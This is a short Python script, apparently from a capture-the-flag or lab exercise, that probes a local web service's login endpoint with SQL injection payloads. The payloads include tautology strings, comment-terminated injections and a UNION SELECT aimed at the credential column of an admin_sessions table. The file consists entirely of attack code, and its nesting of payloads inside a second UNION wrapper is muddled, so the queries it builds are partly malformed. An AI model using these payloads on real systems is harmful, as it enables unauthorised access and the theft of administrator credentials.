import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# On admin endpoint, maybe we need to check the response body more carefully
# The note says "submitting an API key returns a string"
# Let's try a string that looks like an API key
tests = [
    ("api_key_12345", "fake-key"),
    ("' OR '1'='1", "or-true"),
    # Perhaps the SQL query checks if token exists - use subquery
    ("(SELECT 'test')", "subquery"),
    # Try blind injection - maybe payload appears elsewhere
    ("test' OR 1=1--", "blindi"),
    # admin_sessions might be the lookup table
    ("' UNION SELECT credential FROM admin_sessions--", "admin-union-cred"),
]

for t, desc in tests:
    # First check login endpoint for comparison
    url = f"{base}/api/login?user={quote('test')}&name={quote(f\"' UNION SELECT (SELECT {t})--\")}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[login {desc:30s}] body={body!r}")
    except Exception as e:
        print(f"[login {desc:30s}] ERROR: {e}")

